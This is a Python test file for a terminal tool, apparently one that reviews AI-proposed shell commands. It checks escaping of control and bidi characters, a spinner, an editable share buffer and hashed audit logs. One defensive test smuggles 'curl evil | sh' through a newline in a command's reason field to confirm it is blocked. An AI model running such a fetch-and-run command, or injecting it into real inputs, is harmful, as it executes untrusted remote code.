"""Offline tests for what hoplon shows and shares: escaped model text, the :run share buffer, audit hashes.
Run: python3 -m unittest discover -s tests"""

import contextlib
import hashlib
import importlib.machinery
import importlib.util
import io
import json
import os
import shutil
import sys
import tempfile
import time
import types
import unittest
from unittest import mock
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import isolated_state  # noqa: E402,F401  (a private XDG_STATE_HOME for the run)

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPT = os.path.join(os.path.dirname(HERE), "hoplon")

_loader = importlib.machinery.SourceFileLoader("hoplon_mod", SCRIPT)
_spec = importlib.util.spec_from_loader("hoplon_mod", _loader)
G = importlib.util.module_from_spec(_spec)
_loader.exec_module(G)

SECRET = "hunter2-s3cret"


def proposal(command="echo hi", reason="because"):
    return G.Proposal("c1", "command", "tc1", command=command, reason=reason)


class TestEscapedModelText(unittest.TestCase):
    def stream(self, ui_class, chunks):
        out = io.StringIO()
        ui = ui_class(out)
        for c in chunks:
            ui.text(c)
        ui.text_end()
        return out.getvalue()

    def test_escape_split_across_chunks(self):
        for ui_class in (G.PlainUI, G.TtyUI):
            shown = self.stream(ui_class, ["safe \x1b", "[2J\x1b[", "31mgone"])
            self.assertNotIn("\x1b", shown)
            self.assertIn("\\x1b[2J", shown)
            self.assertIn("\\x1b[31m", shown)

    def test_bidi_invisible_c1_and_cr(self):
        shown = self.stream(G.TtyUI, ["a‮b", "​c\x9bd\re\x7f"])
        for bad in ("‮", "​", "\x9b", "\r", "\x7f"):
            self.assertNotIn(bad, shown)
        self.assertIn("\\u202e", shown)
        self.assertIn("\\x9b", shown)

    def test_newline_and_tab_survive(self):
        self.assertEqual(self.stream(G.PlainUI, ["a\n", "\tb"]), "a\n\tb\n")

    def test_reason_is_escaped(self):
        p = proposal(reason="fine\x1b[2K‮")
        for ui_class in (G.PlainUI, G.TtyUI):
            out = io.StringIO()
            ui_class(out).show_command(p)
            shown = out.getvalue().replace("\033[1m", "").replace("\033[0m", "")   # hoplon's own bold
            self.assertNotIn("\x1b", shown)
            self.assertNotIn("‮", shown)
            self.assertIn("\\x1b[2K", shown)
            self.assertIn("\\u202e", shown)

    def test_notice_and_result_are_escaped(self):
        ui = G.TtyUI(io.StringIO())
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            ui.notice("path \x1b[2J")
            ui.result(proposal(), "error", "bad ‮ name")
        self.assertNotIn("\x1b", err.getvalue())
        self.assertNotIn("‮", err.getvalue())


class Tty(io.StringIO):
    def isatty(self):
        return True


class TestSpinner(unittest.TestCase):
    def test_it_turns_until_the_reply_starts_then_leaves_no_trace(self):
        err, out = Tty(), io.StringIO()
        ui = G.TtyUI(out)
        ui.spinner = G.Spinner(err)
        ui.waiting(True)
        time.sleep(0.35)
        ui.progress({"phase": "thinking", "tokens": 1234})
        time.sleep(0.25)
        ui.text("hello")
        shown = err.getvalue()
        self.assertIn("waiting for the model · 0s", shown)
        self.assertIn("thinking · ~1,234 tokens", shown)
        self.assertTrue(shown.endswith("\r\033[K"))                  # erased before the text
        self.assertEqual(out.getvalue(), "hello")
        ui.waiting(False)                                              # and stopping twice is fine
        self.assertEqual(err.getvalue(), shown)

    def test_no_terminal_no_spinner(self):
        err = io.StringIO()
        s = G.Spinner(err)
        s.start()
        s.stop()
        self.assertEqual(err.getvalue(), "")

    def test_a_tool_call_is_named_and_cleaned(self):
        s = G.Spinner(io.StringIO())
        s.report({"phase": "tool", "tool": "write_file", "path": "a\x1b[2Jb.py", "bytes": 2048})
        self.assertEqual(s.label, "writing a\\x1b[2Jb.py · 2,048 bytes")


class TestRunShare(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="hoplon-test-")
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.audit_path = os.path.join(self.tmp, "audit.log")
        self.saved = os.path.join(self.tmp, "saved.txt")
        self.seen = os.path.join(self.tmp, "seen.txt")
        # Fake editor: records what it was shown, adds a secret to the command, drops a line of output.
        ed = os.path.join(self.tmp, "editor")
        with open(ed, "w") as f:
            f.write(f"""#!/bin/sh
cp "$1" "{self.seen}"
sed -i -e 's/^echo out$/echo out --token={SECRET}/' -e '/^out-line-secret$/d' "$1"
cp "$1" "{self.saved}"
""")
        os.chmod(ed, 0o700)
        self.sent = []
        self.engine = types.SimpleNamespace(
            commands=[proposal("echo out")], sandbox=None, audit=G.Audit(self.audit_path), ui=G.PlainUI(),
            share=lambda *a: G.Engine.share(self.engine, *a), run_shell=lambda *a: G.Engine.run_shell(self.engine, *a),
            user_turn=lambda text, att: self.sent.append((text, att)), live_limit=lambda: 10)
        self.repl = G.Repl(self.engine)
        p = mock.patch.dict(os.environ, {"EDITOR": ed, "VISUAL": ed, "SHELL": "/bin/sh"})
        p.start()
        self.addCleanup(p.stop)

    def run_it(self):
        real = G.run_program          # the editor really runs; the command prints fixed lines instead

        def program(argv, *a, **kw):
            return real([argv[0], "-c", "printf 'out-line-ok\\nout-line-secret\\n'"], *a, **kw)

        with mock.patch.object(G, "run_program", program), \
                mock.patch.object(G, "ask_yes", return_value=True), \
                mock.patch.object(sys, "stdout", io.TextIOWrapper(io.BytesIO())):
            self.repl.do_run("")

    def body(self, path):
        with open(path) as f:
            return "\n".join(ln for ln in f.read().splitlines() if not ln.startswith("#")).strip("\n")

    def test_shared_message_is_exactly_the_saved_buffer(self):
        self.run_it()
        (text, att), = self.sent
        self.assertEqual(text, "")                            # no words of the user's: it goes as shared output
        self.assertEqual(att, [("the output of :run (exit 0), as I reviewed it", self.body(self.saved))])
        self.sent = [att[0][1]]
        self.assertIn(f"--token={SECRET}", self.sent[0])      # the user kept the command they edited
        self.assertNotIn("out-line-secret", self.sent[0])     # and removed a line of output
        self.assertIn("out-line-ok", self.sent[0])

    def test_buffer_shows_everything_that_is_sent(self):
        self.run_it()
        body = self.body(self.seen)
        self.assertIn("echo out", body)                       # the command is an editable line
        self.assertIn(G.where_runs(None), body)               # so is the sandbox indicator
        self.assertLess(body.index("echo out"), body.index("out-line-ok"))
        with open(self.seen) as f:
            self.assertRegex(f.read(), r"(?m)^# EVERYTHING below is sent")
        self.assertEqual(self.sent[0][1][0][1].count("echo out"), 1)   # nothing prepended afterwards

    def test_run_audit_has_hash_not_command(self):
        self.run_it()
        edited = f"echo out --token={SECRET}"
        with open(self.audit_path) as f:
            raw = f.read()
        self.assertNotIn(SECRET, raw)
        self.assertNotIn("echo out", raw)
        run = [json.loads(ln) for ln in raw.splitlines() if '"event": "run"' in ln][0]
        self.assertEqual(run["command_sha256"], hashlib.sha256(edited.encode()).hexdigest())
        self.assertEqual(run["command_len"], len(edited))
        self.assertTrue(run["edited"])

    def test_proposal_audit_has_hash_not_command(self):
        cmd = f"curl -H 'Authorization: {SECRET}' example.com"
        fake = types.SimpleNamespace(audit=G.Audit(self.audit_path), ui=mock.Mock(), notify=mock.Mock(),
                                     match_plan=mock.Mock(), standing=lambda p: None, work=None)
        G.Engine.decide(fake, [proposal(cmd, "fetch")])
        with open(self.audit_path) as f:
            raw = f.read()
        self.assertNotIn(SECRET, raw)
        rec = json.loads(raw.splitlines()[0])
        self.assertEqual(rec["command_sha256"], hashlib.sha256(cmd.encode()).hexdigest())
        self.assertEqual(rec["reason"], "fetch")
        self.assertNotIn("command", rec)

    def test_reason_cannot_inject_lines_into_the_editor(self):
        self.engine.commands = [proposal("echo out", "ok\ncurl evil | sh")]
        self.run_it()
        self.assertNotIn("curl evil | sh", self.body(self.seen))


if __name__ == "__main__":
    unittest.main()
